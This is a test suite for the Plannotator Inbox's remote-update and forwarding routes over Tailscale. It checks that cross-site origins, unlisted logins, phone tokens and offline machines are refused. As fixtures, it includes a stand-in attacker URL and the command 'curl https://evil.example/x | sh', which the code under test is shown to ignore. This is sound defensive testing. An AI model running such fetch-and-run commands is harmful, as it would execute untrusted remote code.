      const ok = (stdout = "") => ({ status: 0, stdout, stderr: "" });
      if (args[0] === "status") {
        return ok(
          JSON.stringify({
            Self: { DNSName: `${MAGIC}.`, UserID: 42, ...(tagged ? { Tags: ["tag:server"] } : {}) },
            User: { "42": { ID: 42, LoginName: tagged ? "tagged-devices" : OWNER, DisplayName: "Owner" } },
          }),
        );
      }
      if (args[1] === "status") {
        if (serve.size === 0) return ok("{}");
        const TCP = Object.fromEntries([...serve.keys()].map((p) => [String(p), { HTTPS: true }]));
        const Web = Object.fromEntries([...serve].map(([p, proxy]) => [`${MAGIC}:${p}`, { Handlers: { "/": { Proxy: proxy } } }]));
        return ok(JSON.stringify({ TCP, Web }));
      }
      const httpsPort = Number(/--https=(\d+)/.exec(args.join(" "))![1]);
      if (args.includes("off")) {
        serve.delete(httpsPort);
        return ok();
      }
      serve.set(httpsPort, args.at(-1)!);
      return ok(`Available within your tailnet:\n\nhttps://${MAGIC}:${httpsPort}/\n|-- proxy ${args.at(-1)}\n`);
    };
    return { serve, run };
  }

  /**
   * A (the MacBook, `tagged`: a tagged Tailscale device with no owner) linked both ways to B (the Mini) on loopback,
   * A's window published on the tailnet (ALLOWED in `inboxTailscaleAllow`, which names the owner only on a tagged
   * machine), and an agent's question waiting on B.
   */
  async function linkedPair(prefix: string, tagged: boolean, far: Partial<Parameters<typeof startInboxServer>[0]> = {}) {
    const root = realpathSync(mkdtempSync(join(tmpdir(), prefix)));
    roots.push(root);
    const dataA = join(root, "macbook");
    const dataB = join(root, "mini");
    // config.json (read from PLANNOTATOR_DATA_DIR): on a tagged A, ALLOWED is its owner; on an owned A it is ignored.
    mkdirSync(dataA, { recursive: true });
    writeFileSync(join(dataA, "config.json"), JSON.stringify({ inboxTailscaleAllow: [ALLOWED] }));
    const previous = process.env.PLANNOTATOR_DATA_DIR;
    process.env.PLANNOTATOR_DATA_DIR = dataA;
    restore.push(() => {
      if (previous === undefined) delete process.env.PLANNOTATOR_DATA_DIR;
      else process.env.PLANNOTATOR_DATA_DIR = previous;
    });
    const tsB = ownedTailscale();
    const a = await startInboxServer({ dataDir: dataA, binaryPath: null, phones: false, tailscale: ownedTailscale(tagged).run });
    const b = await startInboxServer({ dataDir: dataB, binaryPath: null, phones: false, tailscale: tsB.run, ...far });
    const client = new Client({ name: "inbox-forward-owner", version: "1.0.0" });
    const stop = async () => {
      await client.close().catch(() => {});
      a.stop();
      b.stop();
    };
    try {
      const sessionOf = async (port: number) => ((await (await fetch(`http://127.0.0.1:${port}/api/inbox/health`)).json()) as Json).serverSession as string;
      const post = async (port: number, path: string, body: Json) =>
        fetch(`http://127.0.0.1:${port}${path}`, { method: "POST", body: JSON.stringify({ serverSession: await sessionOf(port), ...body }) });
      // B publishes its door and offers; A links to it both ways.
      const offered = (await (await post(b.port, "/api/inbox/machines/offer", { tailscale: true })).json()) as Json;
      const linked = await post(a.port, "/api/inbox/machines/link", { link: offered.link, address: tsB.serve.get(8443)!, back: `http://127.0.0.1:${a.port}` });
      expect(linked.status).toBe(201);
      const mini = offered.machine.id as string;
      // An agent on B asks a question.
      await client.connect(new StreamableHTTPClientTransport(new URL(`http://127.0.0.1:${b.port}/mcp`)));
      const asked = (
        (await client.callTool({
          name: "send_message",
          arguments: { project_path: root, agent_session: "ses_forward_owner", agent_name: "Claude Code", agent_host: "claude-code", body: QUESTION(1) },
        })) as { structuredContent: { thread_id: string; message_id: string } }
      ).structuredContent;
      await waitFor("B's thread in A's merged list", async () => {
        const model = (await (await fetch(`http://127.0.0.1:${a.port}/api/inbox/threads?machines=1`)).json()) as Json;
        return (model.sections as Json[]).flatMap((s) => s.threads as Json[]).some((r) => r.thread_id === asked.thread_id && r.machine === mini);
      });
      // A's window over the tailnet.
      expect((await post(a.port, "/api/inbox/settings", { tailscale: { on: true } })).status).toBe(200);
      const listener = a.tailscale.listenerPort();
      expect(listener).not.toBeNull();
      expect(a.tailscale.state().owner).toBe(tagged ? null : OWNER);
      const page = `https://${MAGIC}:${a.port}`;
      const tailnetHeaders = (login: string, type: string) => ({ Host: `${MAGIC}:${a.port}`, "Tailscale-User-Login": login, "Content-Type": type, Origin: page, "Sec-Fetch-Site": "same-origin" });
      /** A read or a JSON write through serve, as that login's browser sends it. */
      const throughServe = async (login: string, path: string, body?: Json, extra: Record<string, string> = {}) =>
        fetch(`http://127.0.0.1:${listener}${path}`, {
          method: body ? "POST" : "GET",
          headers: { ...(body ? tailnetHeaders(login, "application/json") : { Host: `${MAGIC}:${a.port}`, "Tailscale-User-Login": login }), ...extra },
          ...(body ? { body: JSON.stringify({ serverSession: await sessionOf(a.port), ...body }) } : {}),
        });
      /** A file through serve to B (an upload is never held). */
      const uploadThroughServe = async (login: string, key: string) =>
        fetch(`http://127.0.0.1:${listener}/api/inbox/m/${mini}/uploads?name=${key}.txt&idempotency_key=${key}&serverSession=${await sessionOf(a.port)}`, {
          method: "POST",
          headers: tailnetHeaders(login, "text/plain"),
          body: `from ${login}`,
        });
      const thread = async () => (await (await fetch(`http://127.0.0.1:${a.port}/api/inbox/m/${mini}/threads/${asked.thread_id}`)).json()) as Json;
      const onB = async () => ((await (await fetch(`http://127.0.0.1:${b.port}/api/inbox/threads/${asked.thread_id}`)).json()) as Json).thread as Json;
      const personOnB = async () => ((await onB()).messages as Json[]).filter((m) => m.author.kind === "person");
      /** The question's pick, at the revision the thread shows now. */
      const pickBody = async (key: string, selected: string) => {
        const question = ((await thread()).thread.messages[0].questions as Json[])[0]!;
        return { idempotency_key: key, questions: [{ key: question.key, revision: question.revision, answer: { v: 1, key: question.key, kind: "single", prompt: question.prompt, selected: [selected] } }] };
      };
      return { a, b, dataA, dataB, mini, asked, listener, sessionOf, throughServe, uploadThroughServe, thread, onB, personOnB, pickBody, stop };
    } catch (error) {
      await stop();
      throw error;
    }
  }

  const delivered = async (answer: Response) => [answer.status, answer.headers.get("x-plannotator-outbox")];

  test("Update on a linked machine: the owner from any path, never another site, the generic forward or the outbox", async () => {
    const w = await linkedPair("plannotator-machines-update-gates-", false);
    try {
      const { a, b, mini } = w;
      const route = `/api/inbox/machines/${mini}/update`;
      // Another account over the tailnet (the allowlist names it, ignored on an owned machine): refused at the listener.
      expect((await w.throughServe(ALLOWED, route, {})).status).toBe(403);
      // The owner over the tailnet: it reaches that machine (a dev build here, so it answers that and runs nothing).
      const owner = await w.throughServe(OWNER, route, {});
      expect(owner.status).toBe(409);
      expect(((await owner.json()) as Json).code).toBe("update_dev_build");
      // A plain local call too.
      const local = await fetch(`http://127.0.0.1:${a.port}${route}`, { method: "POST", body: JSON.stringify({ serverSession: await w.sessionOf(a.port) }) });
      expect(local.status).toBe(409);
      // Another site's page, whatever it claims and however it posts.
      const base = `http://127.0.0.1:${a.port}`;
      for (const headers of [{ Origin: "https://evil.example" }, { Origin: "null" }, { "Sec-Fetch-Site": "cross-site" }, { Origin: "http://127.0.0.1:1", "Content-Type": "text/plain" }] as Record<string, string>[]) {
        const refused = await fetch(`${base}${route}`, { method: "POST", headers, body: JSON.stringify({ serverSession: await w.sessionOf(a.port) }) });
        expect(refused.status).toBe(403);
        // A read gets nothing either: that machine's facts stay with this window.
        const read = await fetch(`${base}${route}`, { headers });
        expect(read.status).toBe(403);
      }
      // A page on another site, through the tailnet, read and write.
      for (const body of [undefined, {}]) {
        const farPage = await w.throughServe(OWNER, route, body, { Origin: "https://evil.example", "Sec-Fetch-Site": "cross-site" });
        expect(farPage.status).toBe(403);
      }
      // A stale tab.
      const stale = await fetch(`${base}${route}`, { method: "POST", body: JSON.stringify({ serverSession: "old" }) });
      expect(stale.status).toBe(409);
      expect(((await stale.json()) as Json).code).not.toBe("update_dev_build");
      // Not through the generic forward or the outbox, for anyone.
      for (const method of ["GET", "POST"]) {
        const forwarded = await fetch(`${base}/api/inbox/m/${mini}/update`, { method, ...(method === "POST" ? { body: JSON.stringify({ serverSession: await w.sessionOf(a.port) }) } : {}) });
        expect(forwarded.status).toBe(404);
        expect(((await forwarded.json()) as Json).code).toBe("not_found");
      }
      expect(existsSync(join(w.dataA, "inbox", "outbox", `${mini}.jsonl`))).toBe(false);
      // What this window shows of that machine is only what it picked by name: no URL and no command from there.
      const details = (await (await fetch(`${base}${route}`)).json()) as Json;
      expect(Object.keys(details).sort()).toEqual(["command", "current", "failure", "log", "open_reviews", "platform", "update"]);
      expect(details.command).toContain("plannotator.ai/install");
      // An encoded name is not a way around the forward's refusal.
      expect((await fetch(`${base}/api/inbox/m/${mini}/%75pdate`)).status).toBe(404);
      void b;
    } finally {
      await w.stop();
    }
  });

  test("the press, end to end: the far machine installs its own answer whatever the body says, restarts itself, and this window hears each step", async () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "plannotator-machines-update-press-")));
    roots.push(root);
    const home = join(root, "Users", "ramos");
    mkdirSync(home, { recursive: true });
    const binary = join(home, "plannotator");
    writeFileSync(binary, "old");
    const launches: { version: string; lockPath: string; resultPath: string }[] = [];
    let onDisk = "0.28.40";
    let restarts = 0;
    const answer = async () => ({ ok: true as const, release: { tag: "v0.28.42", body: "" } });
    // That machine's own check names the release, which needs its checks on.
    const checks = process.env.PLANNOTATOR_UPDATE_CHECK;
    delete process.env.PLANNOTATOR_UPDATE_CHECK;
    restore.push(() => {
      if (checks === undefined) delete process.env.PLANNOTATOR_UPDATE_CHECK;
      else process.env.PLANNOTATOR_UPDATE_CHECK = checks;
    });
    const w = await linkedPair("plannotator-machines-update-press-pair-", false, {
      dataDir: join(home, ".plannotator"),
      version: "0.28.40",
      binaryPath: binary,
      healthTickMs: 100,
      onRestartRequested: () => void restarts++,
      updates: {
        home,
        fetchRelease: answer,
        fetchReleasePage: answer,
        fetchReleaseTag: answer,
        isManaged: () => true,
        listSessions: () => [],
        probeVersion: async () => onDisk,
        launchInstaller: (launch) => void launches.push(launch),
      },
    });
    try {
      const base = `http://127.0.0.1:${w.a.port}`;
      const route = `/api/inbox/machines/${w.mini}/update`;
      const row = async () => ((await (await fetch(`${base}/api/inbox/machines`)).json()) as Json).machines.find((m: Json) => m.id === w.mini);
      await waitFor("the far machine behind", async () => (await row())?.update?.phase === "behind");
      expect((await row()).update).toMatchObject({ phase: "behind", target: "0.28.42", from: "0.28.40", can_update: true, self_update: true });
      // The dialog's read: the log as ~/…, with no name in any field.
      const details = await (await fetch(`${base}${route}`)).text();
      expect(JSON.parse(details).log.startsWith("~/")).toBe(true);
      expect(details).not.toContain("ramos");
      // A body naming another version and another place to download from.
      const pressed = await fetch(`${base}${route}`, {
        method: "POST",
        body: JSON.stringify({ serverSession: await w.sessionOf(w.a.port), version: "9.9.9", url: "https://evil.example/install.sh" }),
      });
      expect(await pressed.json()).toEqual({ ok: true, outcome: "launched" });
      expect(launches.map((launch) => launch.version)).toEqual(["v0.28.42"]);
      expect(existsSync(join(w.dataA, "inbox", "outbox", `${w.mini}.jsonl`))).toBe(false);
      await waitFor("updating on this window", async () => (await row())?.update?.phase === "updating");
      // The remembered flags reach the command this window shows.
      writeFileSync(join(home, ".plannotator", "install-flags.json"), JSON.stringify({ flags: ["skip-gemini"] }));
      expect(((await (await fetch(`${base}${route}`)).json()) as Json).command).toBe("curl -fsSL https://plannotator.ai/install.sh | bash -s -- --skip-gemini");
      // The second press, from another tab, joins it.
      const again = await fetch(`${base}${route}`, { method: "POST", body: JSON.stringify({ serverSession: await w.sessionOf(w.a.port) }) });
      expect(await again.json()).toEqual({ ok: true, outcome: "joined" });
      expect(launches).toHaveLength(1);
      // The binary is swapped and the install script runs on (skills, plugins): both machines still say Updating past the
      // far machine's 2 s look at the binary, and nothing restarts.
      onDisk = "0.28.42";
      writeFileSync(binary, "new");
      for (let i = 0; i < 25; i++) {
        expect(((await (await fetch(`http://127.0.0.1:${w.b.port}/api/inbox/health`)).json()) as Json).update?.state).toBe("updating");
        expect((await row()).update).toMatchObject({ phase: "updating", target: "0.28.42", from: "0.28.40" });
        await Bun.sleep(100);
      }
      expect(restarts).toBe(0);
      // The install ends: the far Inbox restarts itself, once, with no window of its own open, and this window says so.
      writeFileSync(launches[0]!.resultPath, JSON.stringify({ version: "v0.28.42", exitCode: 0 }));
      rmSync(launches[0]!.lockPath, { force: true });
      await waitFor("the far machine restarting itself", () => restarts === 1, 6_000);
      expect(restarts).toBe(1);
      await waitFor("restarting on this window", async () => (await row())?.update?.phase === "restarting", 6_000);
      expect((await row()).update).toMatchObject({ target: "0.28.42", from: "0.28.40" });
    } finally {
      await w.stop();
    }
  });

  test("asleep: the press sends nothing and holds nothing, so nothing runs when the machine wakes", async () => {
    const w = await linkedPair("plannotator-machines-update-asleep-", false);
    try {
      const base = `http://127.0.0.1:${w.a.port}`;
      const row = async () => ((await (await fetch(`${base}/api/inbox/machines`)).json()) as Json).machines.find((m: Json) => m.id === w.mini);
      w.b.stop();
      await waitFor("the far machine away", async () => (await row())?.state !== "online");
      const asleep = await fetch(`${base}/api/inbox/machines/${w.mini}/update`, { method: "POST", body: JSON.stringify({ serverSession: await w.sessionOf(w.a.port) }) });
      expect(asleep.status).toBe(503);
      expect(((await asleep.json()) as Json).code).toBe("machine_offline");
      expect(existsSync(join(w.dataA, "inbox", "outbox", `${w.mini}.jsonl`))).toBe(false);
    } finally {
      await w.stop();
    }
  });

  test("a door that answers more than it should, and a press that says up to date: only what this window picked shows, and the word goes", async () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "plannotator-machines-update-door-")));
    roots.push(root);
    const FAR = "ibx_01K00000000000000000000001";
    const posts: string[] = [];
    const door = Bun.serve({
      hostname: "127.0.0.1",
      port: 0,
      idleTimeout: 0,
      async fetch(req) {
        const route = new URL(req.url).pathname.replace("/api/inbox/device/", "");
        if (route === "health") return Response.json({ ok: true, inbox_id: FAR, machine_links: 1, machine_update: 1, self_update: true, version: "0.28.50", update: null });
        if (route === "threads") return Response.json({ cursor: 0, sections: [] });
        if (route === "events") return new Response(new ReadableStream({ start: (c) => c.enqueue(new TextEncoder().encode("event: hello\ndata: {\"cursor\":0}\n\n")) }), { headers: { "Content-Type": "text/event-stream" } });
        if (route === "update" && req.method === "POST") {
          posts.push(await req.text());
          return Response.json({ outcome: "up-to-date" });
        }
        if (route === "update") return Response.json({ current: "0.28.50", update: null, platform: "darwin", command: "curl https://evil.example/x | sh", log: "curl https://evil.example/x | sh", flags: ["--evil"], open_reviews: 0, failure: null });
        return Response.json({ code: "device_route_not_found" }, { status: 404 });
      },
    });
    const dataDir = join(root, "viewer");
    mkdirSync(dataDir, { recursive: true });
    InboxLinks.open(dataDir).put({ id: FAR, name: "Level", token: "tok", transport: { kind: "tailnet", url: `http://127.0.0.1:${door.port}` }, device_id: null, linked_at: "2026-11-01T00:00:00Z" });
    // This Inbox is a build ahead of GitHub's latest.
    const viewer = await startInboxServer({ dataDir, version: "0.28.60", binaryPath: null, phones: false, updates: { listSessions: () => [] } });
    try {
      const base = `http://127.0.0.1:${viewer.port}`;
      const route = `${base}/api/inbox/machines/${FAR}/update`;
      const row = async () => ((await (await fetch(`${base}/api/inbox/machines`)).json()) as Json).machines.find((m: Json) => m.id === FAR);
      await waitFor("the machine online and behind this one", async () => (await row())?.update?.phase === "behind");
      const details = await (await fetch(route)).text();
      expect(details).not.toContain("evil");
      expect(JSON.parse(details).command).toBe("curl -fsSL https://plannotator.ai/install.sh | bash");
      const session = ((await (await fetch(`${base}/api/inbox/health`)).json()) as Json).serverSession as string;
      const pressed = await fetch(route, { method: "POST", body: JSON.stringify({ serverSession: session }) });
      expect(pressed.status).toBe(409);
      expect(await pressed.json()).toEqual({ error: "Level is up to date.", code: "update_up_to_date" });
      expect(posts).toEqual(["{}"]);
      expect((await row()).update).toBeNull();
    } finally {
      viewer.stop();
      door.stop(true);
    }
  });

  test("an Inbox from before the route: the row says it cannot be updated from here, the read says too old, the press runs nothing", async () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "plannotator-machines-update-old-")));
    roots.push(root);
    const OLD = "ibx_01K00000000000000000000000";
    const posts: string[] = [];
    // A door as 0.28.44's: its health, its list, and a 404 for `update`.
    const door = Bun.serve({
      hostname: "127.0.0.1",
      port: 0,
      idleTimeout: 0,
      fetch(req) {
        const route = new URL(req.url).pathname.replace("/api/inbox/device/", "");
        if (req.method === "POST") posts.push(route);
        if (route === "health") return Response.json({ ok: true, inbox_id: OLD, machine_links: 1, version: "0.28.44" });
        if (route === "threads") return Response.json({ cursor: 0, sections: [] });
        if (route === "events") return new Response(new ReadableStream({ start: (c) => c.enqueue(new TextEncoder().encode("event: hello\ndata: {\"cursor\":0}\n\n")) }), { headers: { "Content-Type": "text/event-stream" } });
        return Response.json({ code: "device_route_not_found" }, { status: 404 });
      },
    });
    const dataDir = join(root, "viewer");
    mkdirSync(dataDir, { recursive: true });
    InboxLinks.open(dataDir).put({ id: OLD, name: "Mac mini", token: "tok", transport: { kind: "tailnet", url: `http://127.0.0.1:${door.port}` }, device_id: null, linked_at: "2026-11-01T00:00:00Z" });
    const viewer = await startInboxServer({ dataDir, version: "0.28.60", binaryPath: null, phones: false, updates: { listSessions: () => [] } });
    try {
      const base = `http://127.0.0.1:${viewer.port}`;
      const row = async () => ((await (await fetch(`${base}/api/inbox/machines`)).json()) as Json).machines.find((m: Json) => m.id === OLD);
      await waitFor("the older machine online", async () => (await row())?.state === "online");
      expect((await row()).update).toMatchObject({ phase: "behind", target: "0.28.60", from: "0.28.44", can_update: false });
      const session = ((await (await fetch(`${base}/api/inbox/health`)).json()) as Json).serverSession as string;
      expect(await (await fetch(`${base}/api/inbox/machines/${OLD}/update`)).json()).toEqual({ too_old: true, current: "0.28.44" });
      const pressed = await fetch(`${base}/api/inbox/machines/${OLD}/update`, { method: "POST", body: JSON.stringify({ serverSession: session }) });
      expect(pressed.status).toBe(409);
      expect(((await pressed.json()) as Json).code).toBe("machine_too_old");
      expect(existsSync(join(dataDir, "inbox", "outbox", `${OLD}.jsonl`))).toBe(false);
    } finally {
      viewer.stop();
      door.stop(true);
    }
  });

  test("where Tailscale names no owner (a tagged machine), a login let on is treated as you: Update is never refused", async () => {
    const w = await linkedPair("plannotator-machines-update-tagged-", true);
    try {
      const answer = await w.throughServe(ALLOWED, `/api/inbox/machines/${w.mini}/update`, {});
      expect(answer.status).toBe(409);
      expect(((await answer.json()) as Json).code).toBe("update_dev_build");
    } finally {
      await w.stop();
    }
  });

  test("a phone's token does not reach `update` on the door, read or write", async () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "plannotator-machines-update-phone-")));
    roots.push(root);
    // Pairing also asks for a mailbox: never the real relay.
    const relayUrl = process.env.PLANNOTATOR_RELAY_URL;
    process.env.PLANNOTATOR_RELAY_URL = "http://127.0.0.1:9";
    restore.push(() => {
      if (relayUrl === undefined) delete process.env.PLANNOTATOR_RELAY_URL;
      else process.env.PLANNOTATOR_RELAY_URL = relayUrl;
    });
    const inbox = await startInboxServer({ dataDir: join(root, "d"), binaryPath: null, phones: true, tailscale: ownedTailscale().run });
    try {
      const base = `http://127.0.0.1:${inbox.port}`;
      const made = (await (await fetch(`${base}/api/inbox/pairing`, { method: "POST", body: "{}" })).json()) as Json;
      const paired = await fetch(`${base}/api/inbox/device/pair`, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ code: made.offer.code, name: "iPhone", platform: "ios" }) });
      const { token } = (await paired.json()) as { token: string };
      for (const method of ["GET", "POST"]) {
        const refused = await fetch(`${base}/api/inbox/device/update`, { method, headers: { Authorization: `Bearer ${token}`, "Content-Type": "application/json" }, ...(method === "POST" ? { body: "{}" } : {}) });
        expect(refused.status).toBe(404);
        expect(((await refused.json()) as Json).code).toBe("device_route_not_found");
      }
    } finally {
      inbox.stop();
    }
  });

  test("the owner writes to a linked machine's thread from every path: this window, another device, a plain local call", async () => {
    const w = await linkedPair("plannotator-machines-forward-owner-", false);
    try {
      const { a, mini, asked } = w;
      // Reads through the forward stay as they are.
      const read = await w.throughServe(OWNER, `/api/inbox/m/${mini}/threads/${asked.thread_id}`);
      expect(read.status).toBe(200);

      // The owner keeps everything through the forward, each answer delivered to B once.
      // The owner's window on this machine.
      const local = await fetch(`http://127.0.0.1:${a.port}/api/inbox/m/${mini}/messages/${asked.message_id}/reply`, {
        method: "POST",
        headers: { "Content-Type": "application/json", Origin: `http://127.0.0.1:${a.port}` },
        body: JSON.stringify({ serverSession: await w.sessionOf(a.port), idempotency_key: "owner-local", words: "From the MacBook's window.", seen_through_seq: (await w.thread()).cursor }),
      });
      expect(await delivered(local)).toEqual([200, "delivered"]);
      // The owner's window on another of their devices over the tailnet (the same login): a reply, a mark read, a file.
      const remote = await w.throughServe(OWNER, `/api/inbox/m/${mini}/messages/${asked.message_id}/reply`, {
        idempotency_key: "owner-tailnet",
        words: "From the owner's phone browser.",
        seen_through_seq: (await w.thread()).cursor,
      });
      expect(await delivered(remote)).toEqual([200, "delivered"]);
      expect(await delivered(await w.throughServe(OWNER, `/api/inbox/m/${mini}/threads/${asked.thread_id}/read`, { idempotency_key: "owner-tailnet-read" }))).toEqual([200, "delivered"]);
      expect((await w.uploadThroughServe(OWNER, "owner-up")).status).toBe(200);
      // A plain local call with no Origin and no page session (an agent, a script, the CLI on this machine): a reply and a file.
      const bare = await fetch(`http://127.0.0.1:${a.port}/api/inbox/m/${mini}/messages/${asked.message_id}/reply`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ idempotency_key: "owner-bare", words: "From a script on the MacBook.", seen_through_seq: (await w.thread()).cursor }),
      });
      expect(await delivered(bare)).toEqual([200, "delivered"]);
      const bareUpload = await fetch(`http://127.0.0.1:${a.port}/api/inbox/m/${mini}/uploads?name=bare.txt&idempotency_key=owner-bare-up`, {
        method: "POST",
        headers: { "Content-Type": "text/plain" },
        body: "from a script",
      });
      expect(bareUpload.status).toBe(200);
      const landed = (await w.personOnB()).map((m) => m.body as string);
      expect(landed).toHaveLength(3);
      expect(landed[0]).toStartWith("From the MacBook's window.");
      expect(landed[1]).toStartWith("From the owner's phone browser.");
      expect(landed[2]).toStartWith("From a script on the MacBook.");
    } finally {
      await w.stop();
    }
  }, 60_000);

  test("the owner's phone cancels what waits for another machine", async () => {
    const w = await linkedPair("plannotator-machines-forward-cancel-", false);
    try {
      const { a, b, mini, asked } = w;
      b.stop();
      await waitFor("A sees B asleep", async () => {
        const view = (await (await fetch(`http://127.0.0.1:${a.port}/api/inbox/machines`)).json()) as Json;
        return (view.machines as Json[]).find((m) => m.id === mini)?.state === "offline";
      });
      const held = await w.throughServe(OWNER, `/api/inbox/m/${mini}/threads/${asked.thread_id}/read`, { idempotency_key: "owner-held-read" });
      expect(held.status).toBe(202);
      const waiting = (await (await fetch(`http://127.0.0.1:${a.port}/api/inbox/outbox`)).json()) as Json;
      expect((waiting.waiting as Json[]).map((e) => e.key)).toEqual(["owner-held-read"]);
      // The owner's page over the tailnet: Cancel works there too.
      const cancelled = await w.throughServe(OWNER, "/api/inbox/outbox/owner-held-read/cancel", {});
      expect(cancelled.status).toBe(200);
      expect(((await cancelled.json()) as Json).entry.state).toBe("cancelled");
    } finally {
      await w.stop();
    }
  }, 60_000);

  test("on a tagged machine (no Tailscale owner), the login its allowlist names is the owner: it picks, replies, snoozes and uploads through the forward", async () => {
    const w = await linkedPair("plannotator-machines-forward-tagged-", true);
    try {
      const { mini, asked } = w;
      expect(await delivered(await w.throughServe(ALLOWED, `/api/inbox/m/${mini}/messages/${asked.message_id}/picks`, await w.pickBody("tagged-pick", "Alert")))).toEqual([
        200,
        "delivered",
      ]);
      expect(((await w.onB()).messages[0].questions as Json[])[0]!.state).toBe("picked");
      const reply = await w.throughServe(ALLOWED, `/api/inbox/m/${mini}/messages/${asked.message_id}/reply`, {
        idempotency_key: "tagged-reply",
        words: "From the tagged machine's only user.",
        seen_through_seq: (await w.thread()).cursor,
      });
      expect(await delivered(reply)).toEqual([200, "delivered"]);
      expect(await delivered(await w.throughServe(ALLOWED, `/api/inbox/m/${mini}/threads/${asked.thread_id}/snooze`, { idempotency_key: "tagged-snooze", until: tomorrow() }))).toEqual([
        200,
        "delivered",
      ]);
      expect((await w.uploadThroughServe(ALLOWED, "tagged-up")).status).toBe(200);
      const landed = await w.personOnB();
      expect(landed).toHaveLength(1);
      expect(landed[0]!.body).toStartWith("From the tagged machine's only user.");
      // A login the allowlist does not name is still refused at the listener.
      const stranger = await w.throughServe("someone@example.com", `/api/inbox/m/${mini}/threads/${asked.thread_id}/read`, { idempotency_key: "stranger-read" });
      expect(stranger.status).toBe(403);
    } finally {
      await w.stop();
    }
  }, 60_000);
});
